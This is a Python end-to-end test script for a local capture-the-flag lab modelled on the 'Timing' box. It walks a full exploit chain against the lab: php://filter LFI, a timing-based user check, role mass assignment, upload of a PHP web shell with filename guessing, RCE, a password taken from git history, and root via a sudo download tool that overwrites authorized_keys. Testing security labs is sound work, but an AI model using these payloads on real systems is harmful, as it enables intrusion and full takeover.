#!/usr/bin/env python3
import base64
import email.utils
import hashlib
import http.cookiejar
import http.server
import json
import os
import re
import socketserver
import subprocess
import tempfile
import threading
import time
import urllib.parse
import urllib.request
from pathlib import Path

BASE_URL = os.environ.get("TIMING_BASE_URL", "http://127.0.0.1:18080")
SSH_HOST = os.environ.get("TIMING_SSH_HOST", "127.0.0.1")
SSH_PORT = int(os.environ.get("TIMING_SSH_PORT", "12222"))
LAB_DIR = Path(__file__).resolve().parents[1]
MANIFEST = json.loads((LAB_DIR / "flags/releases/0.1.0.json").read_text())["flags"]


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_get_raw(path, opener=None):
    if opener is None:
        opener = urllib.request.build_opener(NoRedirect)
    try:
        resp = opener.open(f"{BASE_URL}{path}", timeout=10)
        return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", errors="replace")


def check_normal_paths():
    for path in ("/index.php", "/profile.php", "/upload.php", "/logout.php", "/header.php"):
        status, headers, _ = http_get_raw(path)
        assert status == 302, f"{path} expected 302, got {status}"
        assert "login.php" in headers.get("Location", ""), f"{path} missing login.php redirect"

    status, _, body = http_get_raw("/login.php")
    assert status == 200 and "Sign In" in body
    status, _, _ = http_get_raw("/footer.php")
    assert status == 200
    status, _, _ = http_get_raw("/css/style.css")
    assert status == 200
    status, _, body = http_get_raw("/image.php?img=images/user-icon.png")
    assert status == 200 and len(body) > 50

    for bad in ("../etc/passwd", "/etc/passwd", "file:///etc/passwd"):
        status, _, body = http_get_raw(f"/image.php?img={urllib.parse.quote(bad)}")
        assert "Hacking attempt detected!" in body, f"Filter failed on {bad}"
    print("normal_paths_and_filter passed")


def check_lfi_source():
    _, _, b64 = http_get_raw("/image.php?img=php://filter/convert.base64-encode/resource=db_conn.php")
    src = base64.b64decode(b64.strip()).decode("utf-8")
    assert MANIFEST["lfi_source"] in src, f"lfi_source flag not found in db_conn.php: {src}"
    print("lfi_source passed")


def check_timing_and_login():
    t0 = time.monotonic()
    req_bad = urllib.request.Request(
        f"{BASE_URL}/login.php?login=true",
        data=urllib.parse.urlencode({"user": "nonexistent_user_xyz", "password": "x"}).encode(),
        method="POST",
    )
    with urllib.request.urlopen(req_bad, timeout=10) as r:
        r.read()
    dt_bad = time.monotonic() - t0

    t1 = time.monotonic()
    req_good = urllib.request.Request(
        f"{BASE_URL}/login.php?login=true",
        data=urllib.parse.urlencode({"user": "aaron", "password": "wrong_password"}).encode(),
        method="POST",
    )
    with urllib.request.urlopen(req_good, timeout=10) as r:
        r.read()
    dt_good = time.monotonic() - t1

    assert dt_good - dt_bad >= 0.8, f"Expected timing gap >=0.8s, got good={dt_good:.3f}s bad={dt_bad:.3f}s"

    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    login_req = urllib.request.Request(
        f"{BASE_URL}/login.php?login=true",
        data=urllib.parse.urlencode({"user": "aaron", "password": "aaron"}).encode(),
        method="POST",
    )
    with opener.open(login_req, timeout=10) as resp:
        body = resp.read().decode("utf-8")
        assert "You are logged in as user" in body, body
    print("timing_and_login passed")
    return opener


def check_mass_assignment_and_www_data(opener):
    # Without role=1, upload.php redirects to index.php
    with opener.open(f"{BASE_URL}/upload.php", timeout=10) as resp:
        assert "Admin Panel" not in resp.read().decode("utf-8")

    # Mass assignment role=1
    upd_req = urllib.request.Request(
        f"{BASE_URL}/profile_update.php",
        data=urllib.parse.urlencode({
            "firstName": "Aaron",
            "lastName": "Smith",
            "email": "aaron@timing.htb",
            "company": "Timing Corp",
            "role": "1",
        }).encode(),
        method="POST",
    )
    with opener.open(upd_req, timeout=10) as resp:
        data = json.loads(resp.read().decode("utf-8"))
        assert str(data["role"]) == "1", data

    # Upload predictable .jpg payload
    boundary = "----TimingE2EBoundary7MA4YWxkTrZu0gW"
    payload = b"<?php if(isset($_REQUEST['c'])){ system($_REQUEST['c']); } ?>"
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="fileToUpload"; filename="e2e.jpg"\r\n'
        "Content-Type: image/jpeg\r\n\r\n"
    ).encode() + payload + f"\r\n--{boundary}--\r\n".encode()

    up_req = urllib.request.Request(
        f"{BASE_URL}/upload.php",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with opener.open(up_req, timeout=10) as resp:
        up_text = resp.read().decode("utf-8")
        date_hdr = resp.headers["Date"]
        assert "The file has been uploaded." in up_text, up_text

    ts = int(email.utils.parsedate_to_datetime(date_hdr).timestamp())
    # Check ts and ts-1/ts+1 in case of second boundary
    found_flag = None
    for cand_ts in (ts, ts - 1, ts + 1):
        fname = hashlib.md5(f"$file_hash{cand_ts}".encode()).hexdigest() + "_e2e.jpg"
        rce_req = urllib.request.Request(
            f"{BASE_URL}/image.php?img=images/uploads/{fname}",
            data=urllib.parse.urlencode({"c": "cat /var/www/.private/www_data.flag"}).encode(),
            method="POST",
        )
        with opener.open(rce_req, timeout=10) as resp:
            txt = resp.read().decode("utf-8", errors="replace").strip()
            if MANIFEST["www_data"] in txt:
                found_flag = fname
                break
    assert found_flag is not None, "Failed to recover www_data flag via upload + LFI"
    print("mass_assignment_and_www_data passed")
    return found_flag


def web_exec(opener, fname, cmd):
    req = urllib.request.Request(
        f"{BASE_URL}/image.php?img=images/uploads/{fname}",
        data=urllib.parse.urlencode({"c": cmd}).encode(),
        method="POST",
    )
    with opener.open(req, timeout=10) as resp:
        return resp.read().decode("utf-8", errors="replace")


def check_user_and_root(opener, fname):
    # Recover /opt/source-files-backup.zip via web_exec
    b64_zip = web_exec(opener, fname, "base64 -w0 /opt/source-files-backup.zip").strip()
    zip_bytes = base64.b64decode(b64_zip)
    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        zip_path = tmp_path / "backup.zip"
        zip_path.write_bytes(zip_bytes)
        subprocess.run(["unzip", "-q", str(zip_path), "-d", str(tmp_path)], check=True)
        git_log = subprocess.check_output(
            ["git", "-C", str(tmp_path / "backup"), "log", "-p"], text=True
        )
        m = re.search(r"-\s*\$pdo\s*=.*?'([^']+)'\s*\);", git_log)
        assert m, f"Could not find old password in git log:\n{git_log}"
        aaron_pass = m.group(1)

        # SSH as aaron to read user.txt
        ssh_base = [
            "sshpass", "-p", aaron_pass,
            "ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-p", str(SSH_PORT), f"aaron@{SSH_HOST}",
        ]
        user_flag = subprocess.check_output(ssh_base + ["cat /home/aaron/user.txt"], text=True).strip()
        assert user_flag == MANIFEST["user"], f"Unexpected user flag: {user_flag}"
        print("user_flag passed")

        # Generate ephemeral SSH keypair for root escalation via sudo netutils
        key_path = tmp_path / "id_ed25519"
        subprocess.run(["ssh-keygen", "-t", "ed25519", "-N", "", "-f", str(key_path)], check=True, stdout=subprocess.DEVNULL)
        pub_key = (tmp_path / "id_ed25519.pub").read_text().strip()

        serve_dir = tmp_path / "www"
        serve_dir.mkdir()
        (serve_dir / "index.html").write_text(pub_key + "\n")

        class QuietHandler(http.server.SimpleHTTPRequestHandler):
            def __init__(self, *args, **kwargs):
                super().__init__(*args, directory=str(serve_dir), **kwargs)
            def log_message(self, format, *args):
                pass

        httpd = socketserver.TCPServer(("0.0.0.0", 0), QuietHandler)
        http_port = httpd.server_address[1]
        t = threading.Thread(target=httpd.serve_forever, daemon=True)
        t.start()
        try:
            # Determine host IP reachable from container (docker0 gateway or host)
            gw_ip = subprocess.check_output(
                ssh_base + ["ip route | awk '/default/ {print $3}'"], text=True
            ).strip()
            # Use .axelrc in /home/aaron (Ubuntu 18.04 sudo preserves $HOME)
            escalate_cmd = (
                f"printf 'default_filename = /root/.ssh/authorized_keys\\n' > ~/.axelrc && "
                f"printf '1\\nhttp://{gw_ip}:{http_port}/\\n2\\n' | sudo /usr/bin/netutils >/dev/null"
            )
            subprocess.run(ssh_base + [escalate_cmd], check=True)
        finally:
            httpd.shutdown()

        root_ssh = [
            "ssh", "-i", str(key_path),
            "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-p", str(SSH_PORT), f"root@{SSH_HOST}",
        ]
        root_flag = subprocess.check_output(root_ssh + ["cat /root/root.txt"], text=True).strip()
        assert root_flag == MANIFEST["root"], f"Unexpected root flag: {root_flag}"
        print("root_flag passed")


def main():
    check_normal_paths()
    check_lfi_source()
    opener = check_timing_and_login()
    fname = check_mass_assignment_and_www_data(opener)
    check_user_and_root(opener, fname)
    print("ALL TIMING E2E CHECKS PASSED")


if __name__ == "__main__":
    main()
